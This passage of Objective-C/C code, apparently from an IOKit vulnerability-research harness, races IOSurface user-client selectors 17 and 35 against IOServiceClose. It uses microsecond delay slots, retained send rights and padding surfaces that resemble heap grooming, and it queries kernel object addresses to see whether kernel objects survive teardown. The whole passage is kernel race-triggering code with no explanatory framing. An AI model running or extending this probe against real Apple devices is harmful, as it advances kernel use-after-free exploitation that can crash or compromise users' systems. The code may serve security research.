                                io->callAsyncMethod(srConnB, 17, wakePort, nRef, 2, NULL, 0, bIn, sizeof(bIn), NULL, NULL, NULL, NULL);
                        }

                        // Bounded concurrent teardown/registration timing probe on isolated connections (sel=17 vs IOServiceClose)
                        // Retain an extra send right so IOServiceClose triggers stop() in kernel without dropping local port name first
                        int raceOk = 0, raceNotReady = 0, raceInvDest = 0, raceOther = 0, raceRx = 0, racePostRx = 0, raceOthIdx = -1;
                        int slotOk[6] = {0}, slotInv[6] = {0}, slotOth[6] = {0};
                        kern_return_t raceLastAdd = KERN_SUCCESS, raceOthCode = KERN_SUCCESS;
                        mach_port_t raceWake = MACH_PORT_NULL, padWake = MACH_PORT_NULL;
                        if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &raceWake) == KERN_SUCCESS &&
                            mach_port_insert_right(mach_task_self(), raceWake, raceWake, MACH_MSG_TYPE_MAKE_SEND) == KERN_SUCCESS) {
                            if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &padWake) == KERN_SUCCESS &&
                                mach_port_insert_right(mach_task_self(), padWake, padWake, MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS) {
                                mach_port_mod_refs(mach_task_self(), padWake, MACH_PORT_RIGHT_RECEIVE, -1);
                                padWake = MACH_PORT_NULL;
                            }
                            mach_port_t padDstPort = (padWake != MACH_PORT_NULL) ? padWake : raceWake;
                            dispatch_group_t rGrp = dispatch_group_create();
                            dispatch_queue_t rQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                            for (int ri = 0; ri < 36; ri++) {
                                kp_io_connect_t rConn = 0;
                                if (io->serviceOpen(srSvc, mach_task_self(), 0, &rConn) != KERN_SUCCESS || !rConn) continue;
                                NSMutableArray *padSurfs = [NSMutableArray array];
                                if (luOut) {
                                    uint64_t rLuIn = (uint64_t)bSid;
                                    size_t rLuSz = 0xc68;
                                    io->callMethod(rConn, 4, &rLuIn, 1, NULL, 0, NULL, NULL, luOut, &rLuSz);
                                    for (int pi = 0; pi < 16; pi++) {
                                        IOSurfaceRef ps = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                                        if (ps) {
                                            uint64_t pLuIn = (uint64_t)IOSurfaceGetID(ps);
                                            size_t pLuSz = 0xc68;
                                            io->callMethod(rConn, 4, &pLuIn, 1, NULL, 0, NULL, NULL, luOut, &pLuSz);
                                            uint64_t pRef[2] = { 0x4b50383000000000ULL + (uint64_t)pi, 0 };
                                            uint64_t pIn[3] = { 0x11220000ULL + (uint64_t)pi, pLuIn, 0x1ULL };
                                            if (io->callAsyncStructMethod) {
                                                io->callAsyncStructMethod(rConn, 17, padDstPort, pRef, 2, pIn, sizeof(pIn), NULL, NULL);
                                            } else {
                                                io->callAsyncMethod(rConn, 17, padDstPort, pRef, 2, NULL, 0, pIn, sizeof(pIn), NULL, NULL, NULL, NULL);
                                            }
                                            [padSurfs addObject:(__bridge id)ps];
                                            CFRelease(ps);
                                        }
                                    }
                                }
                                kern_return_t retainKr = mach_port_mod_refs(mach_task_self(), rConn, MACH_PORT_RIGHT_SEND, 1);
                                __block kern_return_t thAddKr = KERN_FAILURE;
                                __block atomic_int gate = 0;
                                const int rDelays[6] = { 12, 13, 14, 15, 16, 17 };
                                int delaySlot = ri % 6;
                                int selDelayUs = rDelays[delaySlot];
                                dispatch_group_async(rGrp, rQ, ^{
                                    uint64_t rRef[2] = { 0x4b50373500000001ULL + (uint64_t)ri, 0 };
                                    uint64_t rIn[3] = { 0x3344556677889900ULL + (uint64_t)ri, (uint64_t)bSid, 0x99aabbccddeeff00ULL };
                                    atomic_fetch_add_explicit(&gate, 1, memory_order_release);
                                    while (atomic_load_explicit(&gate, memory_order_acquire) < 3) {
                                    }
                                    if (selDelayUs > 0) usleep((useconds_t)selDelayUs);
                                    thAddKr = io->callAsyncStructMethod ?
                                        io->callAsyncStructMethod(rConn, 17, raceWake, rRef, 2, rIn, sizeof(rIn), NULL, NULL) :
                                        io->callAsyncMethod(rConn, 17, raceWake, rRef, 2, NULL, 0, rIn, sizeof(rIn), NULL, NULL, NULL, NULL);
                                });
                                dispatch_group_async(rGrp, rQ, ^{
                                    atomic_fetch_add_explicit(&gate, 1, memory_order_release);
                                    while (atomic_load_explicit(&gate, memory_order_acquire) < 3) {
                                    }
                                    if (probeSurfB) {
                                        uint64_t bUcSc[2] = { (uint64_t)bSid, 0 };
                                        io->callMethod(rConn, 14, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                        io->callMethod(rConn, 15, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                        io->callMethod(srConn, 14, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                        io->callMethod(srConn, 15, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                        uint32_t tOldP = 0;
                                        IOSurfaceIncrementUseCount(probeSurfB);
                                        IOSurfaceDecrementUseCount(probeSurfB);
                                        IOSurfaceSetPurgeable(probeSurfB, kIOSurfacePurgeableVolatile, &tOldP);
                                        IOSurfaceSetPurgeable(probeSurfB, kIOSurfacePurgeableNonVolatile, &tOldP);
                                    }
                                });
                                while (atomic_load_explicit(&gate, memory_order_acquire) < 2) {
                                }
                                atomic_store_explicit(&gate, 3, memory_order_release);
                                io->serviceClose(rConn);
                                dispatch_group_wait(rGrp, DISPATCH_TIME_FOREVER);
                                [padSurfs removeAllObjects];
                                if (retainKr == KERN_SUCCESS) {
                                    mach_port_deallocate(mach_task_self(), rConn);
                                }
                                kp_io_connect_t repConns[4] = {0};
                                for (int rpi = 0; rpi < 4; rpi++) {
                                    io->serviceOpen(srSvc, mach_task_self(), 0, &repConns[rpi]);
                                }
                                for (int rpi = 0; rpi < 4; rpi++) {
                                    if (repConns[rpi]) io->serviceClose(repConns[rpi]);
                                }
                                raceLastAdd = thAddKr;
                                if (thAddKr == KERN_SUCCESS) {
                                    raceOk++;
                                    slotOk[delaySlot]++;
                                } else if (thAddKr == (kern_return_t)0xe00002d8) {
                                    raceNotReady++;
                                } else if (thAddKr == (kern_return_t)0x10000003 || thAddKr == (kern_return_t)0x10000004 || thAddKr == (kern_return_t)0xe00002c0) {
                                    raceInvDest++;
                                    slotInv[delaySlot]++;
                                } else {
                                    if (raceOther == 0) {
                                        raceOthCode = thAddKr;
                                        raceOthIdx = ri;
                                    }
                                    raceOther++;
                                    slotOth[delaySlot]++;
                                }
                            }
                            if (padWake != MACH_PORT_NULL) {
                                mach_port_mod_refs(mach_task_self(), padWake, MACH_PORT_RIGHT_SEND, -1);
                                mach_port_mod_refs(mach_task_self(), padWake, MACH_PORT_RIGHT_RECEIVE, -1);
                            }
                            // Drain any pending async messages cleanly before releasing port
                            KPWakeRxMsg rMsg;
                            for (int di = 0; di < 24; di++) {
                                memset(&rMsg, 0, sizeof(rMsg));
                                if (mach_msg(&rMsg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(rMsg), raceWake, 5, MACH_PORT_NULL) == KERN_SUCCESS) {
                                    raceRx++;
                                } else {
                                    break;
                                }
                            }
                            // Trigger post-close surface transition (sel=14/15 + userspace) to verify whether any node survived stop()
                            if (probeSurfB) {
                                uint64_t bUcSc[2] = { (uint64_t)bSid, 0 };
                                io->callMethod(srConn, 14, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                io->callMethod(srConn, 15, bUcSc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                uint32_t rOldP = 0;
                                IOSurfaceIncrementUseCount(probeSurfB);
                                IOSurfaceDecrementUseCount(probeSurfB);
                                IOSurfaceSetPurgeable(probeSurfB, kIOSurfacePurgeableVolatile, &rOldP);
                                IOSurfaceSetPurgeable(probeSurfB, kIOSurfacePurgeableNonVolatile, &rOldP);
                                for (int di = 0; di < 24; di++) {
                                    memset(&rMsg, 0, sizeof(rMsg));
                                    if (mach_msg(&rMsg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(rMsg), raceWake, 10, MACH_PORT_NULL) == KERN_SUCCESS) {
                                        racePostRx++;
                                    } else {
                                        break;
                                    }
                                }
                            }
                            mach_port_mod_refs(mach_task_self(), raceWake, MACH_PORT_RIGHT_SEND, -1);
                            mach_port_mod_refs(mach_task_self(), raceWake, MACH_PORT_RIGHT_RECEIVE, -1);
                        } else if (raceWake != MACH_PORT_NULL) {
                            mach_port_mod_refs(mach_task_self(), raceWake, MACH_PORT_RIGHT_RECEIVE, -1);
                        }
                        if (probeSurfB) CFRelease(probeSurfB);

                        uint64_t evIn0[2] = { (uint64_t)realSid, 0ULL };
                        uint64_t evOut0 = 0; uint32_t evCnt0 = 1;
                        kern_return_t evKr0 = io->callMethod(srConn, 35, evIn0, 2, NULL, 0, &evOut0, &evCnt0, NULL, NULL);
                        mach_port_type_t evPt0 = 0;
                        mach_port_urefs_t evRefs0 = 0;
                        if (evKr0 == KERN_SUCCESS && evOut0) {
                            mach_port_type(mach_task_self(), (mach_port_name_t)evOut0, &evPt0);
                            mach_port_get_refs(mach_task_self(), (mach_port_name_t)evOut0, MACH_PORT_RIGHT_SEND, &evRefs0);
                        }
                        uint64_t evOut0b = 0; uint32_t evCnt0b = 1;
                        kern_return_t evKr0b = io->callMethod(srConn, 35, evIn0, 2, NULL, 0, &evOut0b, &evCnt0b, NULL, NULL);
                        mach_port_urefs_t evRefs0b = 0;
                        if (evKr0b == KERN_SUCCESS && evOut0b) {
                            mach_port_get_refs(mach_task_self(), (mach_port_name_t)evOut0b, MACH_PORT_RIGHT_SEND, &evRefs0b);
                        }
                        int evSame0 = (evKr0 == KERN_SUCCESS && evKr0b == KERN_SUCCESS && evOut0 && evOut0 == evOut0b) ? 1 : 0;
                        uint64_t evIn1[2] = { (uint64_t)realSid, 1ULL };
                        uint64_t evOut1 = 0; uint32_t evCnt1 = 1;
                        kern_return_t evKr1 = io->callMethod(srConn, 35, evIn1, 2, NULL, 0, &evOut1, &evCnt1, NULL, NULL);
                        mach_port_type_t evPt1 = 0;
                        mach_port_urefs_t evRefs1 = 0;
                        if (evKr1 == KERN_SUCCESS && evOut1) {
                            mach_port_type(mach_task_self(), (mach_port_name_t)evOut1, &evPt1);
                            mach_port_get_refs(mach_task_self(), (mach_port_name_t)evOut1, MACH_PORT_RIGHT_SEND, &evRefs1);
                        }
                        uint64_t evIn2[2] = { (uint64_t)realSid, 2ULL };
                        uint64_t evOut2 = 0; uint32_t evCnt2 = 1;
                        kern_return_t evKr2 = io->callMethod(srConn, 35, evIn2, 2, NULL, 0, &evOut2, &evCnt2, NULL, NULL);
                        uint32_t evKindMask = 0;
                        for (uint64_t ek = 0; ek < 32; ek++) {
                            uint64_t ekIn[2] = { (uint64_t)realSid, ek };
                            uint64_t ekOut = 0; uint32_t ekCnt = 1;
                            kern_return_t ekKr = io->callMethod(srConn, 35, ekIn, 2, NULL, 0, &ekOut, &ekCnt, NULL, NULL);
                            if (ekKr == KERN_SUCCESS) {
                                evKindMask |= (1U << (uint32_t)ek);
                                if (ekOut) mach_port_deallocate(mach_task_self(), (mach_port_name_t)ekOut);
                            }
                        }
                        // Check port limits attribute & kernel object metadata on evOut0 (avoid raw mach_msg send which raises EXC_GUARD)
                        kern_return_t evAttrKr = KERN_FAILURE, evKoKr = KERN_NOT_SUPPORTED;
                        mach_port_msgcount_t evQLim = 0;
                        unsigned int evKoType = 0, evKoAddr = 0;
                        if (evKr0 == KERN_SUCCESS && evOut0) {
                            mach_port_limits_t lim = {0};
                            mach_msg_type_number_t limCnt = MACH_PORT_LIMITS_INFO_COUNT;
                            evAttrKr = mach_port_get_attributes(mach_task_self(), (mach_port_name_t)evOut0, MACH_PORT_LIMITS_INFO, (mach_port_info_t)&lim, &limCnt);
                            if (evAttrKr == KERN_SUCCESS) evQLim = lim.mpl_qlimit;
                            typedef kern_return_t (*kp_mpko_fn)(ipc_space_t, mach_port_name_t, unsigned int *, unsigned int *);
                            kp_mpko_fn mpkoFn = (kp_mpko_fn)dlsym(RTLD_DEFAULT, "mach_port_kernel_object");
                            if (mpkoFn) {
                                evKoKr = mpkoFn(mach_task_self(), (mach_port_name_t)evOut0, &evKoType, &evKoAddr);
                            }
                        }
                        // Track sel[35] port liveness across CFRelease(surf) and IOServiceClose(conn) after binding sid35 via sel[4]
                        mach_port_type_t evPtPre = 0, evPtSurfRel = 0, evPtConnCls = 0;
                        mach_port_urefs_t evRefsCls = 0;
                        uint64_t evOut35 = 0;
                        kern_return_t evLu35Kr = (kern_return_t)0xe00002bd, evCall35Kr = (kern_return_t)0xe00002bd;
                        IOSurfaceRef surf35 = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                        uint32_t sid35 = surf35 ? IOSurfaceGetID(surf35) : 0;
                        kp_io_connect_t conn35 = 0;
                        if (sid35 && io->serviceOpen(srSvc, mach_task_self(), 0, &conn35) == KERN_SUCCESS && conn35) {
                            uint8_t *lu35Buf = (uint8_t *)calloc(1, 0xc68);
                            if (lu35Buf) {
                                uint64_t lu35In = (uint64_t)sid35;
                                size_t lu35Sz = 0xc68;
                                evLu35Kr = io->callMethod(conn35, 4, &lu35In, 1, NULL, 0, NULL, NULL, lu35Buf, &lu35Sz);
                                free(lu35Buf);
                            }
                            uint64_t in35[2] = { (uint64_t)sid35, 0ULL };
                            uint32_t cnt35 = 1;
                            evCall35Kr = io->callMethod(conn35, 35, in35, 2, NULL, 0, &evOut35, &cnt35, NULL, NULL);
                            if (evCall35Kr == KERN_SUCCESS && evOut35) {
                                mach_port_type(mach_task_self(), (mach_port_name_t)evOut35, &evPtPre);
                                CFRelease(surf35);
                                surf35 = NULL;
                                mach_port_type(mach_task_self(), (mach_port_name_t)evOut35, &evPtSurfRel);
                                io->serviceClose(conn35);
                                conn35 = 0;
                                mach_port_type(mach_task_self(), (mach_port_name_t)evOut35, &evPtConnCls);
                                mach_port_get_refs(mach_task_self(), (mach_port_name_t)evOut35, MACH_PORT_RIGHT_SEND, &evRefsCls);
                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOut35);
                            } else {
                                io->serviceClose(conn35);
                                conn35 = 0;
                            }
                        }
                        if (surf35) CFRelease(surf35);
                        // Also check sel[36] (IOSurfaceSharedEvent) port type, refs, kernel object, and IOServiceClose lifecycle
                        kern_return_t s36Kr = (kern_return_t)0xe00002bd, s36KoKr = KERN_NOT_SUPPORTED;
                        mach_port_type_t s36PtPre = 0, s36PtCls = 0;
                        mach_port_urefs_t s36Refs = 0;
                        unsigned int s36KoType = 0, s36KoAddr = 0;
                        uint64_t s36Out[2] = {0, 0};
                        kp_io_connect_t conn36 = 0;
                        if (io->serviceOpen(srSvc, mach_task_self(), 0, &conn36) == KERN_SUCCESS && conn36) {
                            uint64_t in36Ev = 0ULL;
                            uint32_t cnt36Ev = 2;
                            s36Kr = io->callMethod(conn36, 36, &in36Ev, 1, NULL, 0, s36Out, &cnt36Ev, NULL, NULL);
                            if (s36Kr == KERN_SUCCESS && s36Out[0]) {
                                mach_port_type(mach_task_self(), (mach_port_name_t)s36Out[0], &s36PtPre);
                                mach_port_get_refs(mach_task_self(), (mach_port_name_t)s36Out[0], MACH_PORT_RIGHT_SEND, &s36Refs);
                                typedef kern_return_t (*kp_mpko36_fn)(ipc_space_t, mach_port_name_t, unsigned int *, unsigned int *);
                                kp_mpko36_fn mpko36 = (kp_mpko36_fn)dlsym(RTLD_DEFAULT, "mach_port_kernel_object");
                                if (mpko36) {
                                    s36KoKr = mpko36(mach_task_self(), (mach_port_name_t)s36Out[0], &s36KoType, &s36KoAddr);
                                }
                            }
                            io->serviceClose(conn36);
                            conn36 = 0;
                            if (s36Kr == KERN_SUCCESS && s36Out[0]) {
                                mach_port_type(mach_task_self(), (mach_port_name_t)s36Out[0], &s36PtCls);
                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)s36Out[0]);
                            }
                        }
                        if (evKr2 == KERN_SUCCESS && evOut2) mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOut2);
                        if (evKr1 == KERN_SUCCESS && evOut1) mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOut1);
                        if (evKr0b == KERN_SUCCESS && evOut0b) mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOut0b);
                        if (evKr0 == KERN_SUCCESS && evOut0) mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOut0);
                        uint64_t evInZ[2] = { 0ULL, 0ULL };
                        uint64_t evOutZ = 0; uint32_t evCntZ = 1;
                        kern_return_t evKrZ = io->callMethod(srConn, 35, evInZ, 2, NULL, 0, &evOutZ, &evCntZ, NULL, NULL);
                        if (evKrZ == KERN_SUCCESS && evOutZ) mach_port_deallocate(mach_task_self(), (mach_port_name_t)evOutZ);
                        // Post-stop retained-connection binding & notify registration check (verifies +0xf1 absent in 27.0.1)
                        kern_return_t pcClsKr = KERN_FAILURE, pcLuKr = KERN_FAILURE, pcAddKr = KERN_FAILURE;
                        kern_return_t pc14Kr = KERN_FAILURE, pc15Kr = KERN_FAILURE, pcRemKr = KERN_FAILURE;
                        int pcRx = 0, pcInUsePre = -1, pcInUsePost = -1;
                        mach_port_type_t pcPt = 0;
                        kp_io_connect_t pcConn = 0;
                        mach_port_t pcWake = MACH_PORT_NULL;
                        IOSurfaceRef pcSurf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                        uint32_t pcSid = pcSurf ? IOSurfaceGetID(pcSurf) : realSid;
                        if (pcSurf) pcInUsePre = IOSurfaceIsInUse(pcSurf) ? 1 : 0;
                        if (io->serviceOpen(srSvc, mach_task_self(), 0, &pcConn) == KERN_SUCCESS && pcConn) {
                            kern_return_t pcRet = mach_port_mod_refs(mach_task_self(), pcConn, MACH_PORT_RIGHT_SEND, 1);
                            pcClsKr = io->serviceClose(pcConn);
                            mach_port_type(mach_task_self(), pcConn, &pcPt);
                            if (pcRet == KERN_SUCCESS &&
                                mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &pcWake) == KERN_SUCCESS &&
                                mach_port_insert_right(mach_task_self(), pcWake, pcWake, MACH_MSG_TYPE_MAKE_SEND) == KERN_SUCCESS) {
                                if (luOut) {
                                    uint64_t pcLuIn = (uint64_t)pcSid;
                                    size_t pcLuSz = 0xc68;
                                    pcLuKr = io->callMethod(pcConn, 4, &pcLuIn, 1, NULL, 0, NULL, NULL, luOut, &pcLuSz);
                                }
                                uint64_t pcRef[2] = { 0x4b50383100000001ULL, 0x4b50504300000001ULL };
                                uint64_t pcIn[3] = { 0x5566778899aabbccULL, (uint64_t)pcSid, 0x99aabbccddeeff00ULL };
                                pcAddKr = io->callAsyncStructMethod ?
                                    io->callAsyncStructMethod(pcConn, 17, pcWake, pcRef, 2, pcIn, sizeof(pcIn), NULL, NULL) :
                                    io->callAsyncMethod(pcConn, 17, pcWake, pcRef, 2, NULL, 0, pcIn, sizeof(pcIn), NULL, NULL, NULL, NULL);
                                uint64_t pcUc[2] = { (uint64_t)pcSid, 0 };
                                pc14Kr = io->callMethod(pcConn, 14, pcUc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                pc15Kr = io->callMethod(pcConn, 15, pcUc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                if (pcSurf) {
                                    IOSurfaceIncrementUseCount(pcSurf);
                                    IOSurfaceDecrementUseCount(pcSurf);
                                    uint32_t pcOldP = 0;
                                    IOSurfaceSetPurgeable(pcSurf, kIOSurfacePurgeableVolatile, &pcOldP);
                                    IOSurfaceSetPurgeable(pcSurf, kIOSurfacePurgeableNonVolatile, &pcOldP);
                                    pcInUsePost = IOSurfaceIsInUse(pcSurf) ? 1 : 0;
                                }
                                KPWakeRxMsg pcMsg;
                                for (int pi = 0; pi < 4; pi++) {
                                    memset(&pcMsg, 0, sizeof(pcMsg));
                                    if (mach_msg(&pcMsg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof(pcMsg), pcWake, 25, MACH_PORT_NULL) == KERN_SUCCESS) {
                                        pcRx++;
                                    } else {
                                        break;
                                    }
                                }
                                pcRemKr = io->callMethod(pcConn, 18, NULL, 0, pcIn, sizeof(pcIn), NULL, NULL, NULL, NULL);
                            }
                            if (pcRet == KERN_SUCCESS) {
                                mach_port_deallocate(mach_task_self(), pcConn);
                            }
                            if (pcWake != MACH_PORT_NULL) {
                                mach_port_mod_refs(mach_task_self(), pcWake, MACH_PORT_RIGHT_SEND, -1);
                                mach_port_mod_refs(mach_task_self(), pcWake, MACH_PORT_RIGHT_RECEIVE, -1);
                            }
                        }
                        if (pcSurf) CFRelease(pcSurf);
                        // Race sel=35 (create/copy surface event Mach port) vs IOServiceClose across 0..10us
                        // Diagnostic: track sid values and test props vs global + lock on sel=4 failure
                        NSMutableDictionary *evRProps = [props mutableCopy];
                        evRProps[@"IOSurfaceIsGlobal"] = @YES;
                        int evRaceOk = 0, evRaceInv = 0, evRaceOth = 0, evLuOk = 0, evRaceKo = 0, evCreateNull = 0;
                        int evLuPropOk = 0, evLuGlobOk = 0, evLuRetryOk = 0;
                        int evSlotOk[6] = {0}, evSlotInv[6] = {0}, evSlotOth[6] = {0};
                        kern_return_t evRaceOthKr = KERN_SUCCESS, evLuFirstErr = KERN_SUCCESS;
                        uint32_t evOkSidFirst = 0, evFailSidFirst = 0, evFbSidFirst = 0;
                        NSString *evFailDiag = @"none";
                        dispatch_queue_t evQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                        dispatch_group_t evGrp = dispatch_group_create();
                        const int evDelays[6] = { 16, 18, 20, 22, 24, 28 };
                        typedef kern_return_t (*kp_mpko_r35_fn)(ipc_space_t, mach_port_name_t, unsigned int *, unsigned int *);
                        kp_mpko_r35_fn mpkoR35 = (kp_mpko_r35_fn)dlsym(RTLD_DEFAULT, "mach_port_kernel_object");
                        for (int ei = 0; ei < 24; ei++) {
                            IOSurfaceRef evRSurf = IOSurfaceCreate((__bridge CFDictionaryRef)((ei & 1) ? evRProps : props));
                            if (!evRSurf) {
                                evCreateNull++;
                                continue;
                            }
                            uint32_t evRSid = IOSurfaceGetID(evRSurf);
                            kp_io_connect_t evConn = 0;
                            if (io->serviceOpen(srSvc, mach_task_self(), 0, &evConn) != KERN_SUCCESS || !evConn) {
                                CFRelease(evRSurf);
                                continue;
                            }
                            kern_return_t elr = (kern_return_t)0xe00002bd;
                            uint8_t *evLuBuf = (uint8_t *)calloc(1, 0xc68);
                            if (evLuBuf) {
                                uint64_t evLuIn = (uint64_t)evRSid;
                                size_t evLuSz = 0xc68;
                                elr = io->callMethod(evConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, evLuBuf, &evLuSz);
                                if (elr != KERN_SUCCESS) {
                                    uint32_t evLkSeed = 0;
                                    IOSurfaceLock(evRSurf, 0, &evLkSeed);
                                    IOSurfaceUnlock(evRSurf, 0, &evLkSeed);
                                    evLuSz = 0xc68;
                                    elr = io->callMethod(evConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, evLuBuf, &evLuSz);
                                    if (elr == KERN_SUCCESS) evLuRetryOk++;
                                }
                                if (elr == KERN_SUCCESS) {
                                    if (evOkSidFirst == 0) evOkSidFirst = evRSid;
                                    if (ei & 1) evLuGlobOk++; else evLuPropOk++;
                                    evLuOk++;
                                } else {
                                    if (evFailSidFirst == 0) {
                                        evFailSidFirst = evRSid;
                                        size_t sz4k = 0x1000;
                                        uint8_t *b4k = (uint8_t *)calloc(1, sz4k);
                                        kern_return_t kr4k = b4k ? io->callMethod(evConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, b4k, &sz4k) : (kern_return_t)0xe00002bd;
                                        size_t szS6 = 0xc68;
                                        kern_return_t krS6 = b4k ? io->callMethod(evConn, 6, &evLuIn, 1, NULL, 0, NULL, NULL, b4k, &szS6) : (kern_return_t)0xe00002bd;
                                        IOSurfaceRef lkS = IOSurfaceLookup(evRSid);
                                        size_t szLk = 0xc68;
                                        kern_return_t krLk = (b4k && lkS) ? io->callMethod(evConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, b4k, &szLk) : (kern_return_t)0xe00002bd;
                                        kp_io_connect_t c2 = 0;
                                        kern_return_t krC2 = (b4k && io->serviceOpen(srSvc, mach_task_self(), 0, &c2) == KERN_SUCCESS && c2) ?
                                            io->callMethod(c2, 4, &evLuIn, 1, NULL, 0, NULL, NULL, b4k, &szLk) : (kern_return_t)0xe00002bd;
                                        size_t szSr = 0xc68;
                                        kern_return_t krSr = b4k ? io->callMethod(srConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, b4k, &szSr) : (kern_return_t)0xe00002bd;
                                        size_t szE40 = 0xe40;
                                        uint8_t *bE40 = (uint8_t *)calloc(1, szE40);
                                        kern_return_t krE40 = bE40 ? io->callMethod(evConn, 4, &evLuIn, 1, NULL, 0, NULL, NULL, bE40, &szE40) : (kern_return_t)0xe00002bd;
                                        if (bE40) free(bE40);
                                        mach_port_t fMp = IOSurfaceCreateMachPort(evRSurf);
                                        IOSurfaceRef fLkMp = (fMp != MACH_PORT_NULL) ? IOSurfaceLookupFromMachPort(fMp) : NULL;
                                        uint32_t fMpSid = fLkMp ? IOSurfaceGetID(fLkMp) : 0;
                                        if (fLkMp) CFRelease(fLkMp);
                                        if (fMp != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), fMp);
                                        if (c2) io->serviceClose(c2);
                                        if (lkS) CFRelease(lkS);
                                        if (b4k) free(b4k);
                                        evFailDiag = [NSString stringWithFormat:@"ei=%d,sid=%u,asz=%zu,4k=0x%x(sz=%zu),s6=0x%x(sz=%zu),lk=%d:0x%x,c2=0x%x,sr=0x%x,e40=0x%x(sz=%zu),mp=%u", ei, evRSid, IOSurfaceGetAllocSize(evRSurf), kr4k, sz4k, krS6, szS6, lkS != NULL, krLk, krC2, krSr, krE40, szE40, fMpSid];
                                    }
                                    if (evLuFirstErr == KERN_SUCCESS) evLuFirstErr = elr;
                                    // Retry with fresh surfaces so all 24 race slots exercise sel[35] across 16..28us
                                    for (int rtry = 0; rtry < 4 && elr != KERN_SUCCESS; rtry++) {
                                        IOSurfaceRef fbSurf = IOSurfaceCreate((__bridge CFDictionaryRef)((ei & 1) ? evRProps : props));
                                        if (!fbSurf) break;
                                        uint32_t fbSid = IOSurfaceGetID(fbSurf);
                                        uint64_t fbIn = (uint64_t)fbSid;
                                        size_t fbSz = 0xc68;
                                        kern_return_t fbKr = io->callMethod(evConn, 4, &fbIn, 1, NULL, 0, NULL, NULL, evLuBuf, &fbSz);
                                        if (fbKr == KERN_SUCCESS) {
                                            if (evFbSidFirst == 0) evFbSidFirst = fbSid;
                                            evLuRetryOk++;
                                            CFRelease(evRSurf);
                                            evRSurf = fbSurf;
                                            evRSid = fbSid;
                                            elr = fbKr;
                                        } else {
                                            CFRelease(fbSurf);
                                        }
                                    }
                                }
                                free(evLuBuf);
                            }
                            if (elr != KERN_SUCCESS) {
                                io->serviceClose(evConn);
                                CFRelease(evRSurf);
                                continue;
                            }
                            NSMutableArray *evPadSurfs = [NSMutableArray array];
                            for (int epi = 0; epi < 8; epi++) {
                                IOSurfaceRef eps = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                                if (eps) {
                                    uint64_t epLuIn = (uint64_t)IOSurfaceGetID(eps);
                                    size_t epLuSz = 0xc68;
                                    uint8_t *epBuf = (uint8_t *)calloc(1, 0xc68);
                                    if (epBuf) {
                                        io->callMethod(evConn, 4, &epLuIn, 1, NULL, 0, NULL, NULL, epBuf, &epLuSz);
                                        free(epBuf);
                                    }
                                    [evPadSurfs addObject:(__bridge id)eps];
                                    CFRelease(eps);
                                }
                            }
                            kern_return_t evRet = mach_port_mod_refs(mach_task_self(), evConn, MACH_PORT_RIGHT_SEND, 1);
                            __block atomic_int evGate = 0;
                            __block kern_return_t evCallKr = KERN_FAILURE;
                            __block uint64_t evCallOut = 0;
                            int slotIdx = ei % 6;
                            int evDelay = evDelays[slotIdx];
                            dispatch_group_async(evGrp, evQ, ^{
                                uint64_t eIn[2] = { (uint64_t)evRSid, (uint64_t)(ei & 1) };
                                uint32_t eOc = 1;
                                atomic_store_explicit(&evGate, 1, memory_order_release);
                                while (atomic_load_explicit(&evGate, memory_order_acquire) < 2) {}
                                if (evDelay > 0) usleep((useconds_t)evDelay);
                                evCallKr = io->callMethod(evConn, 35, eIn, 2, NULL, 0, &evCallOut, &eOc, NULL, NULL);
                            });
                            while (atomic_load_explicit(&evGate, memory_order_acquire) < 1) {}
                            atomic_store_explicit(&evGate, 2, memory_order_release);
                            io->serviceClose(evConn);
                            dispatch_group_wait(evGrp, DISPATCH_TIME_FOREVER);
                            [evPadSurfs removeAllObjects];
                            if (evRet == KERN_SUCCESS) mach_port_deallocate(mach_task_self(), evConn);
                            if (evCallKr == KERN_SUCCESS) {
                                evRaceOk++;
                                evSlotOk[slotIdx]++;
                                if (evCallOut) {
                                    if (mpkoR35) {
                                        unsigned int rkoT = 0, rkoA = 0;
                                        if (mpkoR35(mach_task_self(), (mach_port_name_t)evCallOut, &rkoT, &rkoA) == KERN_SUCCESS) {
                                            evRaceKo++;
                                        }
                                    }
                                    mach_port_deallocate(mach_task_self(), (mach_port_name_t)evCallOut);
                                }
                            } else if (evCallKr == (kern_return_t)0x10000003 || evCallKr == (kern_return_t)0x10000004 || evCallKr == (kern_return_t)0xe00002c0) {
                                evRaceInv++;
                                evSlotInv[slotIdx]++;
                            } else {
                                if (evRaceOth == 0) evRaceOthKr = evCallKr;
                                evRaceOth++;
                                evSlotOth[slotIdx]++;
                            }
                            CFRelease(evRSurf);
                        }
                        NSString *evSlotStr = [NSString stringWithFormat:@"%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d,%d/%d/%d",
